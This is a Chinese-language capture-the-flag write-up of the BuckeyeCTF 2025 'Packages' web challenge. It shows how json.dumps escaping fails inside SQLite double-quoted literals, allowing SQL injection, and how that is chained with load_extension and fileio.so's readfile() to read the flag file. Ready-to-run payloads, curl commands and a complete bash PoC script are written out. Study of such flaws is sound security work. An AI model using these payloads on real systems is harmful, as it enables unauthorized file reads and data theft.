# Packages Writeup

## 题目信息
- 比赛：BuckeyeCTF 2025
- 类别：web
- 分值：500
- 作者：mbund
- 题目描述：Explore the world of debian/debian-based packages.（一个包搜索的 Flask + SQLite web 应用）
- 协议/端口：http / 8000

## 漏洞总览

本题有两个关键点，组合起来才能读到 flag：

1. **SQL 注入**：用户输入通过 `json.dumps()` 拼接进 SQL，看似被转义，但 `json.dumps` 用反斜杠 `\"` 转义双引号，而 **SQLite 字符串字面量不处理反斜杠转义**。两者转义规则不一致，导致可以在输入里放一个双引号 `"` 直接闭合掉 SQLite 的字符串，从而注入任意 SQL。
2. **可加载扩展（loadable extension）**：代码 `db.enable_load_extension(True)` 打开了 SQLite 的 `load_extension()` 能力；Dockerfile 又把 `sqlite/ext/misc/` 下所有扩展（含 `fileio.so`，提供 `readfile()`/`writefile()`）都编译成了 `.so`。注入 `load_extension('/sqlite/ext/misc/fileio.so')` 即可在数据库里获得读任意文件的能力，进而 `readfile('/app/flag.txt')` 读取 flag。

## 关键源码分析（target/main.py）

```python
import sqlite3, json
from flask import Flask, request, render_template_string

app = Flask(__name__)

# 模块级、跨请求共享的连接（check_same_thread=False），扩展一旦加载就长期可用
db = sqlite3.connect("packages.db", check_same_thread=False)
db.enable_load_extension(True)   # <-- 关键开关
db.row_factory = sqlite3.Row

@app.route("/", methods=["GET"])
def index():
    distro  = request.args.get("distro", "").strip().lower()
    package = request.args.get("package", "").strip().lower()

    sql = "SELECT distro, distro_version, package, package_version FROM packages"
    if distro or package:
        sql += " WHERE "
    if distro:
        sql += f"LOWER(distro) = {json.dumps(distro)}"      # <-- 注入点
    if distro and package:
        sql += " AND "
    if package:
        sql += f"LOWER(package) = {json.dumps(package)}"
    sql += " ORDER BY distro, distro_version, package"

    print(sql)
    results = db.execute(sql).fetchall()                    # 单条 execute，注意不能含分号多语句
    return render_template_string(TEMPLATE, request=request, results=results)
```

要点：
- 输入被 `.strip().lower()` 处理（SQL 关键字大小写不敏感，路径已全小写，无影响）。
- 值用 `json.dumps(distro)` 包裹：它给字符串两端加 `"` 并把内部的 `"` 转义成 `\"`。
- 结果通过 HTML 表格渲染，注入出的列会直接显示在页面上（flag 出现在第一列 `distro` 单元格中）。

## 关键源码分析（target/Dockerfile）

```dockerfile
FROM ghcr.io/astral-sh/uv:debian

RUN apt-get update && apt-get install -y wget gcc make tcl && rm -rf /var/lib/apt/lists/*
RUN wget https://sqlite.org/src/tarball/sqlite.tar.gz?r=release -O sqlite.tar.gz
RUN tar xf sqlite.tar.gz
WORKDIR /sqlite
RUN ./configure
RUN make -j$(nproc)
WORKDIR /sqlite/ext/misc
# 把 ext/misc 下每个扩展源码都编译成 .so（fileio.c -> fileio.so）
RUN for f in *; do gcc -g -fPIC -shared $f -o "${f%.c}.so"; done

ADD main.py pyproject.toml uv.lock seed.sql flag.txt /app/
WORKDIR /app/
RUN /sqlite/sqlite3 packages.db < seed.sql
RUN uv sync --locked
USER 1000
ENV PYTHONUNBUFFERED=1
CMD .venv/bin/python3 main.py
```

要点：
- 编译产物位于 `/sqlite/ext/misc/*.so`，其中 **`/sqlite/ext/misc/fileio.so`** 提供 `readfile(FILE)` / `writefile(FILE,DATA)` 与 `fsdir` 虚表（参见 sqlite 源码 `ext/misc/fileio.c` 头注释：`READFILE(FILE): Read and return the contents of file FILE (type blob) from disk.`）。
- flag 被复制到 `/app/flag.txt`，权限为 644，运行用户 `1000` 可读。
- 进程以 `USER 1000` 运行，`enable_load_extension(True)` 已开，可直接 `load_extension`。

## SQL 注入原理详解（核心）

SQLite 字符串字面量用双引号 `"` 包裹时（DQS 字符串字面量特性），**不支持反斜杠转义**；要转义引号只能把引号写两遍（`""`）。而 Python 的 `json.dumps` 用的是 JSON 规则——用反斜杠转义：`"` → `\"`。

两者规则不一致的后果：

输入 distro = `" or 1=1--`（开头的 `"` 是注入用引号）

`json.dumps` 输出：`"\" or 1=1--"`（注意内部 `"` 被转成 `\"`）

拼进 SQL 后：
```sql
SELECT ... FROM packages WHERE LOWER(distro) = "\" or 1=1--" ORDER BY ...
```

SQLite 解析这段时：
- 第一个 `"` 开始字符串
- `\` 被当作普通字符
- 紧接着的 `"` 闭合字符串 → 字符串内容就是单个反斜杠 `\`
- 于是后面的 ` or 1=1` 进入 SQL 上下文，`--` 把后续（含多余的 `"` 和 `ORDER BY`）全部注释掉

最终执行：`... WHERE LOWER(distro) = "\" or 1=1` —— 注入成功。

> 官方依据：https://www.sqlite.org/lang_expr.html#literal_values_constants_ （SQLite 字面量不识别反斜杠转义）

## 利用：分两步拿 flag

由于 `db` 是跨请求共享的连接，扩展加载后会一直保留，所以用 **两次请求**（先加载扩展，再读文件）最稳。注意：`db.execute()` 只允许单条语句，**payload 里不要带分号 `;`**，用 `--` 注释掉尾部即可。

### 第 1 步：加载 fileio 扩展

distro 参数注入：
```
" or 1=1 union select load_extension('/sqlite/ext/misc/fileio.so'),1,1,1--
```

`json.dumps` 只转义开头那个 `"`，单引号 `'`、斜杠、点号都不动，原样进入 SQL。
生成的 SQL（`--` 后全被注释）：
```sql
SELECT distro, distro_version, package, package_version FROM packages
WHERE LOWER(distro) = "\" or 1=1 union select load_extension('/sqlite/ext/misc/fileio.so'),1,1,1
-- " ORDER BY ...
```
- `load_extension(...)` 成功返回 0，该行以 `(0,1,1,1)` 出现在结果表里；
- 若该请求正常返回（HTTP 200 且有结果表），说明扩展已加载。若 500/报错，多半是路径写错或权限问题。

curl（用 `--data-urlencode` 让 curl 自动做 URL 编码，bash 内用 `\"` 转义双引号）：
```bash
curl -s -G "http://target:8000/" \
  --data-urlencode "distro=\" or 1=1 union select load_extension('/sqlite/ext/misc/fileio.so'),1,1,1--"
```

### 第 2 步：读取 /app/flag.txt

扩展加载后，`readfile()` 在同一连接上已可用。再发一次请求：
```
" or 1=1 union select readfile('/app/flag.txt'),1,1,1--
```

curl：
```bash
curl -s -G "http://target:8000/" \
  --data-urlencode "distro=\" or 1=1 union select readfile('/app/flag.txt'),1,1,1--"
```

`readfile('/app/flag.txt')` 返回文件内容（blob），出现在结果表第一列（`Distro` 列）的某个单元格中。

### 提取 flag

页面是 HTML，flag 落在 `<td>` 里。用 grep 直接抓 `bctf{***REDACTED***}`：
```bash
curl -s -G "http://target:8000/" \
  --data-urlencode "distro=\" or 1=1 union select readfile('/app/flag.txt'),1,1,1--" \
  | grep -oE 'bctf\{[^}]*\}'
```

> 也可以用 `char()` 编码路径以规避任何编码疑虑：
> `readfile(char(47,97,112,112,47,102,108,97,103,46,116,120,116))` 等价于 `readfile('/app/flag.txt')`。

### 单请求是否可行？

理论上有人写过把 `load_extension` 与 `readfile` 放进同一个 `UNION SELECT`，但在全新实例上 `readfile` 在扩展加载前尚不存在，单条语句里同时调用不可靠。**两步法（先 load_extension，后 readfile）最稳**，在共享连接上必成功。

## 替代扩展 / 其它路径（备查）

- `fileio.so`：`readfile` / `writefile` / `fsdir` 虚表（本解法用）。
- `shathree.so`：`sha3()`；`completion.so`、`sha1.so`、`ieee754.so` 等均在 `/sqlite/ext/misc/` 下。
- 若 `fileio` 路径有问题，可先用注入 `SELECT name FROM pragma_database_list;` 或读 `/sqlite/ext/misc/` 目录列举 `.so`，但本题路径固定，无需此步。

## 完整 PoC 一键脚本

```bash
#!/usr/bin/env bash
set -e
BASE="http://target:8000/"

# 1) 加载 fileio 扩展
curl -s -G "$BASE" \
  --data-urlencode "distro=\" or 1=1 union select load_extension('/sqlite/ext/misc/fileio.so'),1,1,1--" \
  -o /dev/null

# 2) 读取 flag 并提取
curl -s -G "$BASE" \
  --data-urlencode "distro=\" or 1=1 union select readfile('/app/flag.txt'),1,1,1--" \
  | grep -oE 'bctf\{[^}]*\}' | head -n1
```

## 常见踩坑

| 现象 | 原因 / 解决 |
| --- | --- |
| 请求 1 报 500 | `load_extension` 路径错或权限不足。确认路径为 `/sqlite/ext/misc/fileio.so`（全小写）。 |
| 请求 2 报 `no such function: readfile` | 扩展未加载成功；回到第 1 步确认返回 200。 |
| `sqlite3.Warning: You can only execute one statement at a time` | payload 里带了分号 `;`。去掉分号，只用 `--` 注释。 |
| 页面没有 flag、全是包名 | 没用 `UNION` 或列数不对。必须 4 列：`union select <读出的值>,1,1,1`。 |
| 找不到 `fileio.so` 文件 | 它在容器内 `/sqlite/ext/misc/`，不在 `/app/`。flag 才在 `/app/flag.txt`。 |

## Flag

`***REDACTED***`（格式 `bctf{***REDACTED***}`，从结果表 `Distro` 列读出）

## 参考
- https://gist.github.com/ky28059/e4fd9a90929b465c0c39151e5ea76fdc
- https://ctftime.org/writeup/40482
- https://www.sqlite.org/lang_expr.html#literal_values_constants_
- https://github.com/sqlite/sqlite/blob/master/ext/misc/fileio.c